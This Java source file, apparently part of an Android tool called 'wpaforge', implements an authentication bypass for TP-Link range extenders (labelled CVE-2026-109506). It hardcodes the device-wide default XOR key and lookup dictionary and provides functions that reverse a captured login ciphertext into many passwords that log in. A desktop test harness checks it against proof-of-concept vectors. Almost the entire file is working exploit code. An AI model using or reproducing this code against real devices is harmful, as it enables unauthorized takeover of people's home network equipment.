package io.github.wlmosv_png.wpaforge.audit;

import java.util.ArrayList;
import java.util.List;

/**
 * TP-Link 扩展器认证绕过（CVE-2026-109506）的加解密核心。
 *
 * <h3>漏洞点<\/h3>
 * TP-Link 的 {@code tpEncrypt.min.js} 把登录密码做「XOR + 字典查表」两层加密后发到设备：
 * 密码逐字符 XOR 密钥，结果对字典长度取模，取该位置的字典字符。**XOR 可逆**，
 * 且密钥与字典在登录页里**明文下发**，所以拿到一次登录的密文，就能反推出成千上万个
 * 能产生同一密文、同样能登录的密码 —— 无需暴力、无需先认证。
 *
 * <p>本类 1:1 复刻 PoC（{@code su_encrypt / reverse_su_encrypt / crack_double}），
 * 纯逻辑、无 Android 依赖，可用公开测试向量逐字节对拍。
 */
public final class TpLinkSu {

    private TpLinkSu() {}

    /** 硬编码默认层（每台设备都一样）。 */
    public static final String DEFAULT_KEY = "RDpbLfCPsJZ7fiv";
    public static final String DEFAULT_DICT =
            "yLwVl0zKqws7LgKPRQ84Mdt708T1qQ3Ha7xv3H7NyU84p21BriUWBU43odz3iP4rBL3cD02KZciX"
          + "TysVXiV8ngg6vL48rPJyAUw0HurW20xqxv9aYb4M9wK1Ae0wlro510qXeU07kV57fQMc8L6aLgML"
          + "wygtc0F10a0Dg70TOoouyFhdysuRMO51yY5ZlOZZLEal1h0t9YQW0Ko7oBwmCAHoic4HYbUyVeU3"
          + "sfQ1xtXcPcf1aT303wAQhv66qzW";

    /** PoC 用的可打印字母表。 */
    public static final String PRINTABLE =
            "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
          + "!\"#$%'&()*+,-./:;<=>?@[\\]^_`{|}~ ";

    private static final char PAD = (char) 0xBB;

    /** 复刻 $.su.encrypt：XOR + 字典查表。 */
    public static String suEncrypt(String key, String plaintext, String dictionary) {
        String k = key == null ? "" : key;
        String p = plaintext == null ? "" : plaintext;
        int kl = k.length(), pl = p.length(), dl = dictionary.length();
        int outLen = Math.max(kl, pl);
        StringBuilder out = new StringBuilder(outLen);
        for (int i = 0; i < outLen; i++) {
            int cl = i < pl ? p.charAt(i) : PAD;
            int cr = i < kl ? k.charAt(i) : PAD;
            out.append(dictionary.charAt((cl ^ cr) % dl));
        }
        return out.toString();
    }

    /** 复刻 PoC 的 reverse_su_encrypt：反推一组能产生同一密文的候选明文。 */
    public static List<String> reverseSuEncrypt(String key, String ciphertext,
        String dictionary, String alphabet) {
        List<String> result = new ArrayList<>();
        String k = key == null ? "" : key;
        String c = ciphertext == null ? "" : ciphertext;
        int kl = k.length();

        String relevant = "";
        if (kl == c.length()) {
            String baseCipher = suEncrypt(k, "", dictionary);
            int sameCount = 0;
            boolean lastInBase = false;
            for (int i = 0; i < c.length(); i++) {
                if (c.charAt(i) == baseCipher.charAt(i)) {
                    if (lastInBase) {
                        if (sameCount >= 2) { relevant = c.substring(0, i - 2); break; }
                        sameCount++;
                    } else {
                        sameCount = 1;
                    }
                    lastInBase = true;
                } else {
                    lastInBase = false;
                }
            }
        } else if (kl < c.length()) {
            k = pad(k, c.length());
            relevant = c;
        } else {
            relevant = c;
        }

        if (relevant.length() == 0) return result;

        StringBuilder ss = new StringBuilder();
        int[] idx = new int[0];
        // 逐位置取候选字符集合
        List<List<Character>> perPos = new ArrayList<>();
        for (int i = 0; i < relevant.length(); i++) {
            char ch = relevant.charAt(i);
            List<Character> cand = new ArrayList<>();
            for (int j = 0; j < dictionary.length(); j++) {
                if (dictionary.charAt(j) == ch) {
                    char res = (char) (j ^ k.charAt(i));
                    if (alphabet != null && alphabet.indexOf(res) >= 0) cand.add(res);
                }
            }
            perPos.add(cand);
        }
        product(result, perPos, 0, new StringBuilder());
        return result;
    }

    private static void product(List<String> out, List<List<Character>> sets,
                                int pos, StringBuilder cur) {
        if (pos == sets.size()) { out.add(cur.toString()); return; }
        for (char ch : sets.get(pos)) {
            cur.append(ch);
            product(out, sets, pos + 1, cur);
            cur.deleteCharAt(cur.length() - 1);
        }
    }

    /** 两层反推（会话层 + 默认层），复刻 crack_double。 */
    public static List<String[]> crackDouble(String cipher, String sessionKey, String sessionDict) {
        List<String[]> result = new ArrayList<>();
        for (String mid : reverseSuEncrypt(sessionKey, cipher, sessionDict, DEFAULT_DICT)) {
            for (String plain : reverseSuEncrypt(DEFAULT_KEY, mid, DEFAULT_DICT, PRINTABLE)) {
                result.add(new String[]{mid, plain});
            }
        }
        return result;
    }

    /** 只取第一个候选（避免全量 product 爆内存），返回 {mid, plain} 或 null。 */
    public static String[] firstCrackDouble(String cipher, String sessionKey, String sessionDict) {
        List<String> mids = reverseSuEncrypt(sessionKey, cipher, sessionDict, DEFAULT_DICT);
        if (mids.isEmpty()) return null;
        String mid = mids.get(0);
        List<String> plains = reverseSuEncrypt(DEFAULT_KEY, mid, DEFAULT_DICT, PRINTABLE);
        if (plains.isEmpty()) return null;
        return new String[]{mid, plains.get(0)};
    }

    private static String pad(String s, int len) {
        if (s.length() >= len) return s;
        StringBuilder b = new StringBuilder(s);
        while (b.length() < len) b.append(PAD);
        return b.toString();
    }

    // 桌面自测：与 PoC 测试向量对拍
    public static void main(String[] a) {
        String ct = suEncrypt(DEFAULT_KEY, "ABCDEFGHIJK", DEFAULT_DICT);
        System.out.println("cipher=" + ct);
        System.out.println("y_ct=" + suEncrypt(DEFAULT_KEY, "yBCDEFGHIJK", DEFAULT_DICT));
        System.out.println("d_ct=" + suEncrypt(DEFAULT_KEY, "dBCDEFGHIJK", DEFAULT_DICT));
        List<String> rev = reverseSuEncrypt(DEFAULT_KEY, ct, DEFAULT_DICT, PRINTABLE);
        System.out.println("rev_count=" + rev.size());
        if (!rev.isEmpty()) System.out.println("rev_first=" + rev.get(0));
    }
}